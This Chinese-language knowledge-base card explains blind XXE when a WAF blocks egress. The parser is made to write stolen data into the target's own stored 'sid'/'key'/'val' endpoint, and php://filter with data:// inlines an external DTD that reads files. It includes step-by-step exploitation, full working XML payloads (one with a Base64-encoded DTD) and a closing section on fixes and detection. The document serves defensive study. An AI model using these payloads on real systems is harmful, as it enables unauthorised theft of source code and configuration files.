---
id: web-generic-xxe-waf-no-egress-internal-storage-endpoint-oob
title: WAF 阻断出站与 DNS 的盲 XXE：用同源存储型 GET 端点做回显外带，php://filter/data:// 内联外部 DTD 读文件
type: scenario
domain: web
path: web/generic/xxe
technique: xxe-no-egress-internal-stored-endpoint-oob-php-filter-data-dtd
tags:
- web
- xxe
- blind-xxe
- oob
- waf-bypass
- no-egress
- php
- php-filter
- data-uri
- external-dtd
- exfiltration
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-15'
updated: '2026-12-15'
verification:
  verified_by: V1287
  verified_at: '2026-12-15T05:19:02+08:00'
  notes: 已对照原文及 3 张图核对：图01 DevTools 0.js:formatted 5785 行 a = UF(a, VF, RF + SF) 处断点、Local a 为 <!DOCTYPE foo...SYSTEM "http://localhost/"...> 明文 XML；图02 endpoint.php?sid=... 回显 parameter key="xxe" value="test"；图03 回显 val 为 Base64（PD9waHA...）index.php 内容。同源存储型 GET 端点做回显、WAF 封出站/DNS 判定、php://filter//resource=data:// 内联外部 DTD 读文件的原理与 PoC 均与原文一致；payload 中 data URI 的 Base64 解码后与原文所示 DTD 完全一致（&#38; 分隔）。dedup rec=new，top related（data-uri-upload-external-dtd-oob 需出网到 VPS、oob-exfil 总览、local-dtd-error-based Java 报错回显）均非同一条利用链。原文无 CVE、无组件版本（affected_versions 留空正确），无来源字段，路径合法。未验证点：PoC 未复跑。
url: /docs/web/generic/xxe/web-generic-xxe-waf-no-egress-internal-storage-endpoint-oob/
draft: false
kb_aliases:
- WAF 绕过 OOB XXE
- 不出网盲 XXE
- 同源存储端点回显 XXE
- 内部端点回显通道
- php://filter data:// 内联 DTD
- data URI 外部 DTD
- sid key val 存储端点
- Chrome DevTools 断点改加密 XML
---

## 一句话结论

当目标存在 XXE 但 WAF/防火墙封死全部出站请求（含 DNS）、攻击者既收不到回连也无法托管外部 DTD 时，可改用目标自身“可写可读”的存储型 GET 端点做回显外带：找一个用 `sid`（用户 token）参数、把 `key`/`val` 存进该 sid 账户且之后访问同一端点能回显的接口，让外部实体请求 `http://target/endpoint.php?sid=<sid>&key=xxe&val=<数据>`，再请求该端点读回；读文件时用 `php://filter//resource=data://text/plain;base64,<DTD的base64>` 把外部 DTD 内联进 XML（无需出网、无需上传），DTD 用 `php://filter/convert.base64-encode/resource=file:///...` 读文件并把 `%data;` 拼进 val 参数的 URL。

## 原理

- **盲 XXE 的两条常规路都被堵**：OOB 外带需要目标能出网（加载攻击者 DTD + 回连），报错回显则要求响应带出实体；WAF 阻断出站（HTTP 与 DNS）后两者都不通——原文实测把外部实体指向攻击者监听器长时间无响应，指向 `http://localhost/` 时快速返回且无解析错误（也据此可判断内网/本机可达）。
- **同源存储型端点当“回显通道”**：应用程序常把用户提交的 `key`/`val` 存进账户/资料，之后再在页面上回显；若其会话凭据是 URL 参数（如 `sid`）而非 cookie，攻击者无需登录态即可命中。XXE 让解析器访问 `http://target/endpoint.php?sid=<sid>&key=xxe&val=test`，值被存进服务端；攻击者再用同一 sid 访问端点，`xxe=test` 出现即证明 XXE 打通、同时形成“只走目标自己”的数据回传通道。
- **内联外部 DTD**：读文件需要“参数实体 + 外部 DTD”语法，而攻击者无法出网托管 DTD、目标也没有上传点；PHP 应用的解析器可经 PHP 流包装器加载 URI，于是用 `php://filter//resource=data://text/plain;base64,<b64>` 让解析器从 data URI 读到 Base64 解码后的 DTD 内容：
  - `<!ENTITY % data SYSTEM "php://filter/convert.base64-encode/resource=file:///D:/path/index.php">` —— 读目标文件并 Base64 编码（避免 `<?php`、引号、换行破坏 XML/URL）；
  - `<!ENTITY % param1 '<!ENTITY exfil SYSTEM "http://target/endpoint.php?sid=[session_id]&#38;key=xxe&#38;val=%data;">'>` —— 把 `%data;` 拼进内部存储端点的 `val` 参数；
  - 主 XML 中 `%sp; %param1;` 触发加载，元素体引用 `&exfil;`。
- **前端加密的 XML 参数**：`xml` 参数由前端 JS（WebPack 压缩）加密后再发后端时，可不必逆出加密函数——在 Chrome DevTools 里对加密入口下断点，在加密执行前直接修改明文 XML 再放行，即可向服务端注入任意 XML（调试手段，非漏洞本身）。

## 触发条件

- 目标把用户可控 XML 交给允许 DOCTYPE/外部实体的解析器（PHP libxml 旧版本默认，或未禁用实体加载）。
- WAF/防火墙阻断目标出站 HTTP 与 DNS，但允许访问目标自身/内网地址。
- 存在同源“存储型”GET 端点：参数含用户 token（如 `sid`）+ `key`/`val`，能把值存进该用户账户并可稍后回显，且不依赖 cookie。
- PHP 环境 `php://filter` 与 `data://` 包装器可用；文件内容 Base64 后可放入 GET 参数（长度/字符集允许）。

## 利用步骤

1. 找 XML 入口（`xml` 参数）；若数据在前端被加密，用 Chrome DevTools 在加密前下断点改明文 XML。
2. 验证盲 XXE：XML 中声明外部实体 `<ENTITY xxe SYSTEM "http://target/endpoint.php?sid=[session_id]&key=xxe&val=test">`，在元素里 `&xxe;`；访问 `http://target/endpoint.php?sid=[session_id]` 看 `xxe=test` 是否回显（此前可先用 `http://localhost/` 快速无错确认内网可达）。
3. 制作 DTD：`%data` 用 `php://filter/convert.base64-encode/resource=file:///目标/文件`，`%param1` 定义 `exfil` 实体指向存储端点并把 `%data;` 放进 `val`。
4. 把 DTD 做 Base64 后放进 `php://filter//resource=data://text/plain;base64,<b64>`，在主 XML 的 DOCTYPE 内声明 `%sp`（该 URI）并写 `%sp; %param1;`，元素体引用 `&exfil;`。
5. 发送 XML；访问存储端点 `http://target/endpoint.php?sid=[session_id]`，取回 `val` 中 Base64 文件内容并解码。
6. 换文件路径重复读取源码/配置等。

## PoC

盲 XXE 验证（原文 payload）：

```xml
<!DOCTYPE foo [
   <!ELEMENT foo ANY >
   <!ENTITY xxe SYSTEM "http://target/endpoint.php?sid=[session_id]&key=xxe&val=test">
]>
<paramlimits>
  <component name="L1" min="2" max="100">&xxe;</component>
</paramlimits>
```

访问 `http://target/endpoint.php?sid=[session_id]` 可见 `xxe=test` 回显。

外部 DTD（`php://filter//resource=data://text/plain;base64,<b64>` 解码后）：

```xml
<!ENTITY % data SYSTEM "php://filter/convert.base64-encode/resource=file:///D:/path/index.php">
<!ENTITY % param1 '<!ENTITY exfil SYSTEM "http://target/endpoint.php?sid=[session_id]&#38;key=xxe&#38;val=%data;">'>
```

完整 payload（原文）：

```xml
<!DOCTYPE r [
  <!ELEMENT r ANY >
  <!ENTITY % sp SYSTEM "php://filter//resource=data://text/plain;base64,PCFFTlRJVFkgJSBkYXRhIFNZU1RFTSAicGhwOi8vZmlsdGVyL2NvbnZlcnQuYmFzZTY0LWVuY29kZS9yZXNvdXJjZT1maWxlOi8vL0Q6L3BhdGgvaW5kZXgucGhwIj4NCjwhRU5USVRZICUgcGFyYW0xICc8IUVOVElUWSBleGZpbCBTWVNURU0gImh0dHA6Ly90YXJnZXQvZW5kcG9pbnQucGhwP3NpZD1bc2Vzc2lvbl9pZF0mIzM4O2tleT14eGUmIzM4O3ZhbD0lZGF0YTsiPic+"> %sp; %param1;
]>
<paramlimits>
  <component name="L1" min="2" max="100">&exfil;</component>
</paramlimits>
```

发送后访问 `http://target/endpoint.php?sid=[session_id]`，`val` 中为 Base64 的 `index.php` 内容；解码即得源码。

## 变体与关联

- 常规盲 XXE 外带：[[web-generic-xxe-oob-exfil]]、[[web-generic-xxe-data-uri-upload-external-dtd-oob]]（data URI 上传 + 外部 DTD 参数实体 + php://filter base64 外带）。
- data:// 隐藏 SYSTEM 关键字的过滤绕过：[[web-generic-xxe-data-uri-base64-hide-system-uri]]（其“变体”已提 `php://filter/...resource=data://` 二次编码写法）；本卡是“无出网时把 DTD 内联”的用途。
- 其他“无外网”路线：[[web-generic-xxe-local-dtd-error-based]]（本地 DTD + 报错回显，Java）、[[web-generic-xxe-external-entity-internal-port-scan]]（内网端口探测）、[[web-generic-xxe-reflected-xml-ssrf-internal-service]]（反射 XML 注释攻击内网服务）。
- 边界：若存储端点需 cookie 认证、val 有长度限制放不下 base64 文件、或 `data://`/`php://filter` 被禁用，则改用其他内部回显/分段外带方式。

## 检测与防御

- 修复：禁用 DOCTYPE/外部实体（不设 `LIBXML_NOENT`，PHP 8 起默认不加载外部实体；对 XML 做白名单校验），`libxml_disable_entity_loader(true)`（旧 PHP）。
- 防御：WAF 阻断出站只是缓解，本卡证明仍可借同源端点回显——内部端点也应鉴权（cookie 绑定）、不把 GET 参数持久存储回显。
- 检测：XML 参数出现 `<!DOCTYPE`、`ENTITY`、`SYSTEM`、`php://filter`、`data://`；应用日志里对自身/内网地址的可疑异常请求；存储端点出现 key 异常、value 为长 Base64 的写入。
